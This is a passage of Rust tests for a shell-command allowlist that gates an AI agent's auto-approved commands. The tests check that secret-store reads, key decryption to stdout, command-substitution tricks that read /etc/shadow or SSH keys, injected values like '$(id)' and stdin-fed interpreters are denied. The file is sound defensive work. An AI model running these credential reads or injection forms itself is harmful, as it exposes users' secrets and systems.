        ("aws", "secretsmanager"),          // group name only; every value-returning op is classified
        ("aws", "describe-secret"),         // ARN/name/rotation/tags/version stages — no SecretString
        ("aws", "list-secrets"),            // secret metadata list; API never returns values
        ("aws", "list-secret-version-ids"), // version ids + staging labels; no value
        // gcloud `secrets` (Batch 1): first_arg glob replaced with explicit sub-subs — metadata
        // reads are profiled remote-read, and `versions access` (the only payload-returning
        // action) is profiled credential-read rather than merely omitted from a list.
        ("gcloud", "secrets"), // group name only; the payload read is classified
                               // (Batch-0 TODOs now CLASSIFIED, so gone from here: basecamp `auth token` -> credential-read;
                               //  istioctl `proxy-config secret` -> credential-read.)
    ];
    fn collect(cmd: &str, kind: &DispatchKind, out: &mut Vec<(String, String)>) {
        let subs: &[SubSpec] = match kind {
            DispatchKind::Branching { subs, .. } | DispatchKind::Custom { subs, .. } => subs,
            _ => return,
        };
        for sub in subs {
            let classified = sub.profile.as_deref().is_some_and(|p| p.starts_with("credential-"));
            if smells(&sub.name) && !classified {
                out.push((cmd.to_string(), sub.name.clone()));
            }
            collect(cmd, &sub.kind, out);
        }
    }
    let mut found = Vec::new();
    for (cmd, spec) in TOML_REGISTRY.iter() {
        collect(cmd, &spec.kind, &mut found);
    }
    found.sort();
    found.dedup();
    let violations: Vec<_> = found
        .into_iter()
        .filter(|(c, s)| !GRANDFATHERED.iter().any(|(gc, gs)| gc == c && gs == s))
        .collect();
    assert!(
        violations.is_empty(),
        "credential-smelling subs neither classified (profile=credential-*) nor grandfathered — \
             the vault-read failure mode. Classify or grandfather each:\n{violations:#?}",
    );
}

/// Every `per_database` sub answers the same for its variants as for itself, and the suffix
/// is not a hole.
///
/// Rails 8 defaults to four databases (solid_cache, solid_queue, solid_cable), so rake emits a
/// per-database variant of each schema task — `db:migrate:primary`, `db:create:cache`,
/// `db:drop:queue`. All 56 were denied while the bare task allowed. The suffix is a key from
/// the app's own `config/database.yml`, so it cannot be enumerated; the rule is that the
/// variant is strictly narrower than the base and inherits its classification.
///
/// Enumerated over the registry rather than over a list of Rails tasks, so a sub that opts in
/// later is held to the same contract without anyone remembering this test.
#[test]
fn a_per_database_variant_matches_its_base_and_nothing_else() {
    fn collect(cmd: &str, kind: &DispatchKind, out: &mut Vec<(String, String)>) {
        let subs: &[super::types::SubSpec] = match kind {
            DispatchKind::Branching { subs, .. } | DispatchKind::Custom { subs, .. } => subs,
            _ => return,
        };
        for sub in subs {
            if sub.name_match == super::types::NameMatch::WithDatabaseSuffix {
                out.push((cmd.to_string(), sub.name.clone()));
            }
            collect(cmd, &sub.kind, out);
        }
    }
    let mut opted_in = Vec::new();
    for (cmd, spec) in TOML_REGISTRY.iter() {
        collect(cmd, &spec.kind, &mut opted_in);
    }
    // Eleven subs carry `per_database`; six reach the runtime registry. The other five are
    // `candidate = true` (db:drop, db:rollback, db:reset, db:migrate:redo, db:migrate:reset),
    // which is a compile-time marker for "above the line" and never becomes a runtime sub — so
    // the flag is inert on them and their variants deny as unknown subs, which is the answer
    // we want anyway. They keep the marking because the variants DO exist upstream, and if a
    // base is ever reclassified its variants should follow without a second edit.
    //
    // `db:migrate` is deliberately NOT among them, which is why `db:migrate:primary` — the
    // most common variant of all — still denies. It prefixes `db:migrate:redo`/`:reset`/
    // `:status`, so a suffix cannot be told from a subtask name; `filter_candidates` refuses
    // the marking outright. See TODO.md.
    assert!(opted_in.len() >= 6, "only {} per_database subs found — the registry walk is wrong", opted_in.len());
    // `db:migrate`'s four variants are ENUMERATED rather than rule-matched, because that one
    // task prefixes three others. Asserted here so the two mechanisms are held to the same
    // outcome, and so deleting the enumeration is caught.
    for db in ["primary", "cache", "queue", "cable"] {
        assert!(
            crate::command_verdict(&format!("rails db:migrate:{db}")).is_allowed(),
            "`rails db:migrate:{db}` is a per-database migrate and must classify as db:migrate"
        );
    }
    // …and the sibling TASKS that make the rule unsound for db:migrate must stay denied. If
    // someone ever gets `per_database` onto db:migrate past the build check, this fails.
    for task in ["db:migrate:redo", "db:migrate:reset"] {
        assert_eq!(
            crate::command_verdict(&format!("rails {task}")),
            crate::verdict::Verdict::Denied,
            "`rails {task}` is a destructive subtask, not a database name"
        );
    }

    // The candidate half, asserted directly since the walk cannot see it.
    for denied in ["db:drop:cache", "db:rollback:primary", "db:reset:queue"] {
        assert_eq!(
            crate::command_verdict(&format!("rails {denied}")),
            crate::verdict::Verdict::Denied,
            "`rails {denied}` must stay denied with its base"
        );
    }

    for (cmd, base) in &opted_in {
        let bare = crate::command_verdict(&format!("{cmd} {base}"));
        // The four default Rails database names inherit the base's answer, matching `db:migrate`.
        for db in ["primary", "cache", "queue", "cable"] {
            assert_eq!(crate::command_verdict(&format!("{cmd} {base}:{db}")), bare, "`{cmd} {base}:{db}` must classify as `{cmd} {base}`");
        }
        for hostile in ["production", "staging", "analytics", "reporting_2", "$(id)", "`id`", "$DB", "../etc", "a/b", "nope:extra", ""] {
            assert_eq!(
                crate::command_verdict(&format!("{cmd} {base}:{hostile}")),
                crate::verdict::Verdict::Denied,
                "`{cmd} {base}:{hostile}` must not inherit the base"
            );
        }
    }
}

/// Credential-EXPOSURE corpus ratchet — the ARGUMENT-layer complement to
/// `credential_smelling_subs_are_classified_or_grandfathered` (which guards sub NAMES). A
/// secret-store read whose credential signal lives in the ARGUMENT (`vault kv get secret/x`) or in
/// the tool's whole purpose (`op item get`) is invisible to the name guard, and CANNOT be found
/// generatively: a blind `<read-verb> <secret-word>` probe is vacuous — every positional-accepting
/// sub auto-approves `show secret` (a revision literally named "secret"), 1855 false hits. So the
/// sweep is necessarily a CURATED, researched worklist of credential reads that MUST deny; it only
/// grows as secret-store CLIs are researched, and a gate silently reverting to auto-approve fails
/// here. See docs/design/behavioral-taxonomy-archetypes.md (credential detection).
#[test]
fn credential_store_reads_are_denied() {
    const MUST_DENY: &[&str] = &[
        // 1Password (whole tool is a secret store; item/document get + read return secret material)
        "op item get login",
        "op read op://vault/item/field",
        "op document get key.pem",
        // HashiCorp Vault (read + the KV-v2 sugar kv get)
        "vault read secret/data/x",
        "vault kv get secret/x",
        // AWS (explicit secret/token subs; the get-*/describe-* globs must exclude these)
        "aws secretsmanager get-secret-value --secret-id x",
        "aws ecr get-login-password",
        "aws sts get-session-token",
        "aws ssm get-parameter --name x --with-decryption",
        // GCP
        "gcloud secrets versions access latest --secret=x",
        "gcloud auth print-access-token",
        "gcloud auth print-identity-token",
        // Azure
        "az keyvault secret show --name x --vault-name v",
        // Kubernetes (`get secret -o yaml/json` dumps the base64 `data`). The credential_first_arg
        // mechanism gates every name form: exact, the slash shorthand, qualified, and flag-first.
        "kubectl get secret db-creds -o yaml",
        "kubectl get secrets",
        "kubectl get secret/db-creds -o yaml",
        "kubectl get -o yaml secret db-creds",
        // AWS stored credentials via the config store (value-dependent on the key)
        "aws configure get aws_secret_access_key",
        "aws configure get aws_session_token",
        // Password managers / secret stores (retrieval subs return secret material)
        "bw get password github",
        "bw list items",
        "pass show email/work",
        "pass grep AWS_SECRET",
        "heroku config",
        // credential-minting / password stores
        "gh auth token",
        "doctl auth init",
        "security find-internet-password -s example.com",
    ];
    let leaks: Vec<_> = MUST_DENY.iter().filter(|c| crate::is_safe_command(c)).collect();
    assert!(
        leaks.is_empty(),
        "credential-store reads AUTO-APPROVING (secret disclosure to the caller's context) — each \
             must deny (classify the sub `profile = \"credential-read\"`/`\"credential-mint\"`, or narrow \
             the read-verb glob to exclude the credential action):\n{leaks:#?}",
    );
}

/// A `first_arg` glob admits a VERB or resource name, never a flag. `*` matches any word, and the
/// flag check after it starts one word further on, so an unlisted flag standing where the verb goes
/// was admitted unexamined: `kubectl get --raw /api/v1/secrets` read every Secret through the raw
/// API, and `kubectl get -oyaml secrets` slipped past the Secret gate as an unknown first word.
/// Walks every glob arm in the registry, so a new one is covered the day it lands.
#[test]
fn a_first_arg_glob_never_admits_an_unlisted_flag_in_the_verb_position() {
    fn collect(prefix: &str, kind: &DispatchKind, out: &mut Vec<String>) {
        let DispatchKind::Branching { subs, first_arg, .. } = kind else { return };
        if !first_arg.is_empty() {
            out.push(prefix.to_string());
        }
        for s in subs {
            collect(&format!("{prefix} {}", s.name), &s.kind, out);
        }
    }
    let mut prefixes = Vec::new();
    for (name, spec) in TOML_REGISTRY.iter() {
        collect(name, &spec.kind, &mut prefixes);
    }
    assert!(prefixes.iter().any(|p| p == "kubectl get"), "the walk must reach kubectl get: {prefixes:?}");
    for prefix in &prefixes {
        for tail in ["--sc-unlisted", "--sc-unlisted x", "--sc-unlisted=x", "-Z", "-Zvalue x"] {
            let inv = format!("{prefix} {tail}");
            assert_eq!(crate::command_verdict(&inv), Verdict::Denied, "an unlisted flag in the verb position must deny: {inv}");
        }
    }
    for c in ["kubectl get --raw /api/v1/secrets", "kubectl get --raw=/api/v1/namespaces/x/secrets", "kubectl get -oyaml secrets"] {
        assert!(!crate::is_safe_command(c), "must deny: {c}");
    }
}

/// The `credential_first_arg` mechanism (dispatch_branching): a first-positional glob classifies
/// the invocation as a credential-read (deny) while every other value falls through the allow-glob.
/// Guards the value-dependent credential class — every NAME FORM of the secret resource denies
/// (exact, plural, slash shorthand, qualified, flag-first), and lookalike/other resources allow.
#[test]
fn credential_first_arg_gates_every_secret_name_form() {
    for c in [
        "kubectl get secret db -o yaml", "kubectl get secrets", "kubectl get secret/db -o yaml", "kubectl get secrets/db",
        "kubectl get secret.v1.core db", "kubectl get -o yaml secret db", "kubectl get -n prod secret db",
        "aws configure get aws_secret_access_key", "aws configure get aws_session_token",
        // kubectl resource kinds are case-INSENSITIVE upstream (`get Secret` reads secrets), so
        // every case-variant must deny too — matched via `secret`/`first_arg=["*"]` otherwise.
        "kubectl get Secret db -o yaml", "kubectl get SECRET", "kubectl get Secrets", "kubectl get Secret/db -o yaml",
        "kubectl get SECRET.v1.core db", "aws configure get AWS_SECRET_ACCESS_KEY",
    ] {
        assert!(!crate::is_safe_command(c), "credential first-arg must deny: {c}");
    }
    // kubectl reads several kinds in one call (`pods,secrets`, `pod/a secret/b`), so a credential
    // name is one wherever the glob's arguments put it, not only first.
    for name in ["secret", "secrets", "Secret", "SECRETS", "secret.v1.core"] {
        for args in [
            format!("pods,{name}"),
            format!("{name},pods"),
            format!("all,{name} -o yaml"),
            format!("pod/x {name}/y -o yaml"),
            format!("pods {name}"),
            format!("-n prod pods,{name}"),
            format!("pods -o yaml {name}"),
        ] {
            let c = format!("kubectl get {args}");
            assert!(!crate::is_safe_command(&c), "a credential name in any position must deny: {c}");
        }
    }
    // An unquoted pattern is expanded by the shell against the directory before kubectl or aws
    // sees it, so one that could spell a credential name reads as that name.
    for c in [
        "kubectl get sec*", "kubectl get 'sec*'", "kubectl get s?cret", "kubectl get secr[e]ts", "kubectl get *", "kubectl get pods,*ets",
        "kubectl get S*", "kubectl get secret/*", "kubectl get secret.*", "kubectl get [s]ecret/db", "aws configure get aws_*",
        "aws configure get *token", "kubectl get pods s*",
    ] {
        assert!(!crate::is_safe_command(c), "a pattern that could spell a credential name must deny: {c}");
    }
    // A listed valued short flag may carry its value glued on, as pflag reads it.
    for c in [
        "kubectl get -oyaml pods", "kubectl get -nx pods", "kubectl get -lapp=x pods", "kubectl get -nsecrets pods",
        "kubectl get -nx -oyaml pods", "kubectl get -ojsonpath={.items} pods",
    ] {
        assert!(crate::is_safe_command(c), "a glued listed value must allow: {c}");
    }
    for c in [
        "kubectl get -oyaml secrets", "kubectl get -nx secret/db", "kubectl get -lapp=x pods,secrets", "kubectl get -oyaml pods secrets",
        "kubectl get -Xyaml pods", "kubectl get -wyaml pods",
    ] {
        assert!(!crate::is_safe_command(c), "a glued value must not hide a credential or an unlisted flag: {c}");
    }
    for c in ["kubectl get pod*", "kubectl get p?ds", "kubectl get d?ployments", "aws configure get reg*", "kubectl get deploy*"] {
        assert!(crate::is_safe_command(c), "a pattern no credential name fits must allow: {c}");
    }
    for c in [
        "kubectl get pods,services", "kubectl get pods -n secrets", "kubectl get pods -l app=secret", "kubectl get pod/x service/y -o yaml",
    ] {
        assert!(crate::is_safe_command(c), "a credential word as a flag's value or a lookalike must allow: {c}");
    }
    for c in [
        "kubectl get pods", "kubectl get mycustomresource",
        "kubectl get secretstore db", // a CRD whose name merely starts with "secret" — not gated
        "kubectl get SecretStore db", // …and the case-insensitive deny must not over-gate it
        "kubectl get pod my-pod -o yaml", "aws configure get region", "aws configure get output",
    ] {
        assert!(crate::is_safe_command(c), "non-credential resource/key must allow: {c}");
    }
}

/// Decrypt-to-screen — a top-level `[[command.flag]] classifies="decrypt-read"` or a sub
/// `profile="decrypt-read"` — must (1) DENY at the auto-approve band, so a decrypted secret never
/// silently enters the model's context, and (2) resolve to a `secret = reads` capability (the
/// yolo-only credential tier, reachable only above local-admin — the user's "not below local
/// admin" rule). Walks the registry, so a NEW decrypt tool is covered the instant it declares the
/// classification. Original bug class: `sops -d`, `age -d`, `ansible-vault view`, and the
/// `sops decrypt` subcommand each auto-approved before this.
#[test]
fn decrypt_read_denies_at_the_band_and_is_a_secret_read() {
    use crate::engine::facet::SecretLevel;

    fn collect_decrypt_sub_paths(prefix: &str, kind: &DispatchKind, out: &mut Vec<String>) {
        let subs = match kind {
            DispatchKind::Branching { subs, .. } | DispatchKind::Custom { subs, .. } => subs,
            _ => return,
        };
        for s in subs {
            let path = format!("{prefix} {}", s.name);
            // A sub classified as decrypt-read by its base `profile` (`sops decrypt`)...
            if s.profile.as_deref() == Some("decrypt-read") {
                out.push(path.clone());
            }
            // ...or by an escalating flag on a bimodal sub (`openssl enc -d`).
            for f in &s.flags {
                if f.classifies == "decrypt-read" {
                    out.push(format!("{path} {}", f.name));
                }
            }
            collect_decrypt_sub_paths(&path, &s.kind, out);
        }
    }

    // Every invocation prefix that should classify as decrypt-read: `<cmd> <flag>` (top-level
    // classifying flag), `<cmd> <sub-path>` (a profiled subcommand), and `<cmd> <sub> <flag>`
    // (a flag-classified bimodal sub).
    let mut prefixes = Vec::new();
    for (name, spec) in TOML_REGISTRY.iter() {
        for f in spec.archetype_flags.iter() {
            if f.classifies == "decrypt-read" {
                prefixes.push(format!("{name} {}", f.name));
            }
        }
        collect_decrypt_sub_paths(name, &spec.kind, &mut prefixes);
    }

    assert!(
        prefixes.len() >= 5,
        "expected the known decrypt-read set (sops -d/--decrypt/decrypt, age -d/--decrypt, \
             ansible-vault view), got {}: {prefixes:?}",
        prefixes.len(),
    );

    for prefix in &prefixes {
        let inv = format!("{prefix} ./secrets.file");
        // (1) Denied at the auto-approve band — the safety property.
        assert_eq!(crate::command_verdict(&inv), Verdict::Denied, "decrypt-read must deny at the default band: {inv}",);
        // (2) Resolves to a secret=reads capability — proves it is CLASSIFIED as decrypt-read
        // (yolo-reachable), not merely denied by some unrelated flag rejection.
        let mut parts: Vec<&str> = prefix.split(' ').collect();
        parts.push("./secrets.file");
        let profile = crate::engine::resolve::resolve(&toks(&parts))
            .unwrap_or_else(|| panic!("decrypt-read invocation must resolve via the engine: {inv}"));
        assert!(
            profile.capabilities.iter().any(|c| c.secret.level == SecretLevel::Reads),
            "decrypt-read invocation must carry a secret=reads capability: {inv}",
        );
    }
}

/// Corpus ratchet — known decrypt-to-screen invocations that MUST deny at the auto-approve band.
/// The registry-walking guard above proves DECLARED decrypt-read classifications work; this catches
/// an UNCLASSIFIED sibling shipping open, which is exactly how `ansible-vault decrypt` slipped
/// (gated `view` but not `decrypt`). Hand-curated on purpose — a real disclosure form per tool, so a
/// regression on any specific spelling trips even though the registry walk can't see an unclassified
/// sub. Add a line here whenever a new decrypt surface is researched.
#[test]
fn decrypt_to_screen_corpus_denies() {
    for c in [
        "sops -d secrets.yaml",
        "sops --decrypt secrets.yaml",
        "sops decrypt secrets.yaml",
        "age -d secrets.age",
        "age --decrypt -i k secrets.age",
        "gpg -d secret.gpg",
        "gpg --decrypt secret.gpg",
        "ansible-vault view vault.yml",
        "ansible-vault decrypt vault.yml",
        "ansible-vault decrypt --output - vault.yml",
        "openssl enc -d -in x.enc -k p",
        "openssl smime -decrypt -in m.p7 -inkey k.pem",
        "openssl cms -decrypt -in m -inkey k",
        "openssl cms -EncryptedData_decrypt -in m -secretkey ABCD", // sibling decrypt spelling
        // private-key-to-stdout — decrypt-read unless switched to PUBLIC mode (-pubout/-pubin).
        // -out/-noout are NOT neutralizers: -out's value can be stdout, and -text dumps the private
        // components regardless — so these disclosure/extraction forms all deny (review findings 1+2).
        "openssl rsa -in enc.pem -passin pass:x",
        "openssl rsa -in priv.pem -out /dev/stdout",  // -out value is stdout → still a disclosure
        "openssl rsa -in priv.pem -out -",            // "-" is stdout on modern openssl
        "openssl rsa -in priv.pem -out //dev/stdout", // path-normalization evasion (fail-closed)
        "openssl rsa -in priv.pem -out /dev/stderr",  // stderr reaches the model in merged-output harnesses
        "openssl rsa -in priv.pem -out safe.pem -out /dev/stdout", // duplicate -out (openssl: last-wins)
        "openssl rsa -in k.pem -provider-path -out -provider-path safe.pem", // valued flag swallows -out
        "openssl rsa -in priv.pem -noout -text",      // -text dumps private components past -noout
        "openssl rsa -in priv.pem -pubout -text",     // -text dumps private components past -pubout too
        "openssl pkey -in priv.pem -pubout -text",
        "openssl enc --d -aes-128-cbc -k p -in ct.enc", // openssl --opt alias for -opt
        "openssl cms --decrypt -in m -inkey k",
        "openssl pkcs12 -in f.p12 --noenc",
        "openssl pkey -in priv.pem",
        "openssl ec -in priv.pem",
        "openssl pkcs8 -in priv.pem",
        "openssl pkcs12 -in file.p12 -noenc",
        "openssl pkcs12 -in file.p12 -nodes",
        "openssl pkcs12 -in file.p12 -nodes -out /dev/stdout",
        // gpg implicit decrypt (bare positional, no inspection command)
        "gpg secret.gpg",
        "gpg --verbose secret.gpg",
    ] {
        assert!(!crate::is_safe_command(c), "decrypt-to-screen must deny at the band: {c}");
    }
    // The COMPLEMENT — forms `resolve_openssl` recognizes as NOT a model disclosure must stay
    // allowed: public-key mode (-pubout/-pubin, even with -text: -pubin makes -text public),
    // to-FILE extraction (-out FILE diverts off stdout), -noout validation, the re-encrypted pkcs12
    // default, encrypt/sign, and gpg inspection commands. Guards the resolver against over-denying.
    for c in [
        "openssl rsa -in priv.pem -pubout",
        "openssl pkey -in pub.pem -pubin -text",           // public input → -text is public, safe
        "openssl rsa -in enc.pem -out clean.pem",          // private key to a FILE (off the model)
        "openssl rsa -in priv.pem -noout",                 // validate, no output
        "openssl pkcs12 -in file.p12 -nodes -out key.pem", // unencrypted key to a FILE
        "openssl pkcs12 -in file.p12",                     // default re-encrypts the key
        "openssl enc -d -out plain.txt -k p -in ct.enc",   // decrypt to a FILE
        "openssl enc -e -in x -out x.enc -k p",
        "openssl cms -sign -in m -signer c",
        "gpg --list-keys",
        "gpg --version",
    ] {
        assert!(crate::is_safe_command(c), "a public/to-file/read form must stay allowed: {c}");
    }
}

/// A command-substitution operand (`$(…)` / backtick) evaluates to the CST placeholder
/// `__SAFE_CHAINS_CMDSUB__` — an UNPINNABLE value the static classifier cannot resolve. The
/// verdict layer already worst-cases it (`is_unpinnable` → Machine → Denied), but the simple
/// path gate's `looks_like_path` pre-filter used to reject it (no `/` or `.`) and short-circuit
/// BEFORE the verdict ran, so `shred $(…)`, `base64 $(…)`, `od $(…)`, `tee $(…)` auto-approved
/// with a substituted target the caller controls. The engine-resolved readers (`cat`, `head`)
/// already denied it — this closes the same hole in the legacy pathgate. The invariant: an
/// unpinnable operand is gated identically whether it is a bare positional or glued to a path
/// flag, across every simple-gate reader/writer/destroyer/exec role.
#[test]
fn command_substitution_operand_is_gated_across_simple_gates() {
    for c in [
        "od $(echo /etc/shadow)",        // reader
        "base64 $(echo ~/.ssh/id_rsa)",  // reader (exfil surface)
        "base64 `echo ~/.ssh/id_rsa`",   // backtick spelling of the same
        "shred $(echo /etc/hosts)",      // destroyer
        "tee $(echo /etc/hosts)",        // writer
        "cpio -O$(echo /etc/cron.d/x)",  // glued write flag
        "cpio -O $(echo /etc/cron.d/x)", // separate write flag
    ] {
        assert!(!crate::is_safe_command(c), "unpinnable cmdsub operand must be gated: {c}");
    }
    // Non-vacuity floor: the SAME commands on a plain worktree path stay allowed, so the guard
    // asserts the cmdsub gate, not a blanket deny of these tools.
    for c in ["od ./notes.txt", "base64 ./data.bin", "tee ./out.log"] {
        assert!(crate::is_safe_command(c), "plain worktree operand must stay allowed: {c}");
    }
}

/// openssl accepts `--opt` as an alias for `-opt` on every subcommand, so every decrypt trigger
/// `resolve_openssl` recognizes must deny in BOTH the single-dash and double-dash spelling
/// (adversarial-review finding — `openssl enc --d` decrypted past the exact-match classifier;
/// `resolve_openssl` normalizes the `--` twin). A new decrypt trigger added to the resolver should
/// gain a row here.
#[test]
fn openssl_decrypt_triggers_gate_both_dash_spellings() {
    for (sub, flag) in [
        ("enc", "-d"),
        ("smime", "-decrypt"),
        ("cms", "-decrypt"),
        ("cms", "-EncryptedData_decrypt"),
        ("pkcs12", "-noenc"),
        ("pkcs12", "-nodes"),
    ] {
        let single = format!("openssl {sub} {flag} -in x -k p");
        let double = format!("openssl {sub} -{flag} -in x -k p"); // -flag → --flag
        assert!(!crate::is_safe_command(&single), "single-dash must deny: {single}");
        assert!(!crate::is_safe_command(&double), "double-dash twin must deny: {double}");
    }
}

/// A `File` executor that also caps its positionals must carry a `path_gate`.
///
/// `dispatch_executor` returns the executor's LOCUS verdict instead of running the flag policy
/// (it has to — for an interpreter the tokens after the script are the script's argv, which the
/// command's grammar cannot describe). The side effect is that `max_positional` goes unenforced
/// on that path and any positional past the first is neither counted nor locus-gated. A command
/// that bothered to declare a cap means it, so it needs the gate that composes with the grammar
/// rather than replacing it.
///
/// This is the structural half of the TODO.md entry on that dispatch gap: it cannot fix the
/// dispatch, but it stops the next `executor = "file"` command from inheriting the hole
/// silently. `tilt` and `karma` both shipped it — `tilt ./ok.erb /etc/evil.erb` and
/// `karma start ./ok.conf.js /etc/evil.conf.js` were admitted.
#[test]
fn capped_file_executors_declare_a_path_gate() {
    use crate::registry::types::{ExecutorKind, SubSpec};
    let mut failures = Vec::new();
    let mut checked = 0usize;
    for (name, spec) in TOML_REGISTRY.iter() {
        if name != &spec.name {
            continue; // alias entries share the canonical spec
        }
        // A capped File executor can sit on the command itself, on a `[[command.sub]]` (karma's
        // `start`, reached through `Branching`), or on a handler's fallback (an interpreter).
        let sub_is_capped = |s: &SubSpec| {
            matches!(
                &s.kind,
                DispatchKind::Executor { policy, kind: ExecutorKind::File, .. }
                    if policy.max_positional.is_some()
            )
        };
        let capped_file_executor = match &spec.kind {
            DispatchKind::Executor { policy, kind: ExecutorKind::File, .. } => policy.max_positional.is_some(),
            DispatchKind::Branching { subs, .. } => subs.iter().any(sub_is_capped),
            DispatchKind::Custom { fallback, subs, .. } => {
                fallback
                    .as_ref()
                    .is_some_and(|f| f.executor == Some(ExecutorKind::File) && f.policy.max_positional.is_some())
                    || subs.iter().any(sub_is_capped)
            }
            _ => false,
        };
        if !capped_file_executor {
            continue;
        }
        checked += 1;
        if spec.path_gate.is_none() && !crate::pathgate::central_role_exists(name) {
            failures.push(format!(
                "{name}: declares a File executor with max_positional but no path_gate, so its \
                     cap is dropped on the executor path and extra positionals ship ungated"
            ));
        }
    }
    assert!(checked > 0, "no capped File executor found — the guard is vacuous");
    assert!(failures.is_empty(), "{}", failures.join("\n"));
}

/// `--help` on a write command prints usage and exits. It is not a write with a hidden target.
///
/// The engine worst-cases a write-role behavior with no operand, which is the right default for
/// `rm -f` (where an operand may have been consumed by a flag) but denied every informational
/// invocation of every write command: `rm --help`, `mkdir --help`, `rmdir --version`. Enumerated
/// over the registry so a command that declares write behavior later inherits the fix and the
/// three properties that bound it.
#[test]
fn an_informational_flag_is_not_a_write_but_never_launders_an_operand() {
    use crate::registry::types::PositionalRole;
    let mut checked = 0usize;
    let mut failures = Vec::new();
    for (name, spec) in TOML_REGISTRY.iter() {
        if name != &spec.name {
            continue; // alias entries share the canonical spec
        }
        let Some(behavior) = spec.behavior.as_ref() else { continue };
        if behavior.positionals != PositionalRole::Write {
            continue;
        }
        checked += 1;
        // Informational and operand-free: allowed.
        for flag in ["--help", "--version"] {
            let line = format!("{name} {flag}");
            if !crate::is_safe_command(&line) {
                failures.push(format!("{line}: informational invocation denied"));
            }
        }
        // Still a write with no operand: worst-cased, as before.
        if crate::is_safe_command(name) {
            failures.push(format!("{name}: bare write invocation must not auto-approve"));
        }
        // And the flag must not LAUNDER a real operand — the whole risk of the exemption.
        let laundered = format!("{name} --help /etc/safe-chains-probe");
        if crate::is_safe_command(&laundered) {
            failures.push(format!("{laundered}: --help laundered an out-of-workspace operand"));
        }
    }
    assert!(checked >= 3, "only {checked} write-behavior commands probed — the walk is wrong");
    assert!(failures.is_empty(), "{}", failures.join("\n"));
}

/// STDIN is not a workspace file, for any executor.
///
/// `python3 -`, `node -` and `ruby -` each read their PROGRAM from stdin, so the code being run
/// is neither in the worktree nor anywhere in the command string. The bare `-` was resolving as
/// an ordinary relative path, which classifies worktree-local, so `curl … | python3 -` was
/// auto-approved: remote code execution through the allowlist. `/dev/stdin` and `/dev/fd/0`
/// already denied as absolute foreign paths; only the short spelling slipped.
///
/// Enumerated over the registry rather than over the three interpreters that happen to have it
/// today, so the next `executor = "file"` command cannot inherit the same hole.
#[test]
fn no_file_executor_accepts_stdin_as_its_program() {
    use crate::registry::types::{ExecutorKind, SubSpec};
    let is_file_exec = |k: &DispatchKind| matches!(k, DispatchKind::Executor { kind: ExecutorKind::File, .. });
    let sub_invocations = |name: &str, subs: &[SubSpec]| -> Vec<String> {
        subs.iter().filter(|s| is_file_exec(&s.kind)).map(|s| format!("{name} {} -", s.name)).collect()
    };

    let mut failures = Vec::new();
    let mut checked = 0usize;
    for (name, spec) in TOML_REGISTRY.iter() {
        if name != &spec.name {
            continue; // alias entries share the canonical spec
        }
        let mut invocations = Vec::new();
        if is_file_exec(&spec.kind) {
            invocations.push(format!("{name} -"));
        }
        match &spec.kind {
            DispatchKind::Branching { subs, .. } => {
                invocations.extend(sub_invocations(name, subs));
            }
            DispatchKind::Custom { fallback, subs, .. } => {
                if fallback.as_ref().is_some_and(|f| f.executor == Some(ExecutorKind::File)) {
                    invocations.push(format!("{name} -"));
                }
                invocations.extend(sub_invocations(name, subs));
            }
            _ => {}
        }
        for inv in invocations {
            checked += 1;
            if crate::is_safe_command(&inv) {
                failures.push(format!("{inv}: stdin accepted as the program to run"));
            }
        }
    }
    assert!(checked >= 3, "only {checked} file-executor invocations probed — the walk is wrong");
    assert!(failures.is_empty(), "{}", failures.join("\n"));
}

#[test]
fn toml_registry_rejects_unknown_flags() {
    let mut failures = Vec::new();
    for (name, spec) in TOML_REGISTRY.iter() {
        // grep owns its flag semantics (an unrecognized `--token` is a search PATTERN, not a
        // flag — read-only, so it can't unlock danger); that leniency is covered by the grep_*
        // resolver tests, not this generic deny-unknown sweep. Hookless behavior commands
        // (cat/rm/…) are never skipped; the engine rejects their unknown flags.
        if is_grep_hook(spec) {
            continue;
        }
        match &spec.kind {
                DispatchKind::Policy { policy, .. } | DispatchKind::RequireAny { policy, .. }
                    // Skip only commands that explicitly accept double-dash
                    // unknowns (the dangerous tolerance). Commands using just
                    // `tolerate_unknown_short` are still tested — the whole
                    // point of the narrow split is that they correctly deny
                    // double-dash unknowns.
                    if policy.tolerance.unknown.allows_long() => continue,
                DispatchKind::Custom { .. } => continue,
                _ => {}
            }
        let test = format!("{name} --xyzzy-unknown-42");
        if crate::is_safe_command(&test) {
            failures.push(format!("{name}: accepted unknown flag"));
        }
    }
    assert!(failures.is_empty(), "TOML commands accepted unknown flags:\n{}", failures.join("\n"));
}

/// Data-defined spec: every TOML can declare `examples_safe` and
/// `examples_denied` strings that exercise canonical and alias
/// invocations. This test runs each through `is_safe_command` and
/// flags any drift between the TOML and the runtime dispatcher.
/// Use to lock in alias correctness, security boundaries, and
/// representative agent invocations.
/// A `nested_bare` sub must not accept an UNKNOWN nested subcommand.
///
/// `max_positional` defaults to UNLIMITED, so a sub declaring only `nested_bare = true` takes
/// every following token as an unremarkable positional. Unknown FLAGS deny while unknown
/// POSITIONALS pass, so such an entry reads as "this subcommand is gated" while admitting
/// anything after it. `pulumi config` was exactly that: `pulumi config set k v` and
/// `pulumi config rm k` were approved — mutations of stack configuration, which is remote state
/// under the service backend — and only `--secret` refused, because it happened to be an
/// unlisted flag.
///
/// Read from the TOML SOURCE rather than the lowered registry, because `nested_bare` is folded
/// into a dispatch kind and the property being guarded is a property of what was AUTHORED.
/// Enumerated so a future `nested_bare` sub with no nested subs fails here the day it lands.
#[test]
fn a_nested_bare_sub_refuses_an_unknown_nested_subcommand() {
    fn tomls(dir: &std::path::Path, out: &mut Vec<std::path::PathBuf>) {
        let Ok(entries) = std::fs::read_dir(dir) else { return };
        for e in entries.flatten() {
            let p = e.path();
            if p.is_dir() {
                tomls(&p, out);
            } else if p.extension().is_some_and(|x| x == "toml") {
                out.push(p);
            }
        }
    }
    let mut files = Vec::new();
    tomls(std::path::Path::new("commands"), &mut files);
    assert!(!files.is_empty(), "no command TOMLs found; the guard would be vacuous");

    let mut leaks = Vec::new();
    let mut checked = 0usize;
    for f in files {
        let Ok(text) = std::fs::read_to_string(&f) else { continue };
        let (mut command, mut sub, mut in_sub) = (String::new(), String::new(), false);
        for line in text.lines() {
            let t = line.trim();
            if t == "[[command]]" {
                command.clear();
                in_sub = false;
            } else if t == "[[command.sub]]" {
                sub.clear();
                in_sub = true;
            } else if t.starts_with("[[") {
                in_sub = false;
            } else if let Some(n) = t.strip_prefix("name = \"").and_then(|r| r.strip_suffix('"')) {
                if in_sub && sub.is_empty() {
                    sub = n.to_string();
                } else if !in_sub && command.is_empty() {
                    command = n.to_string();
                }
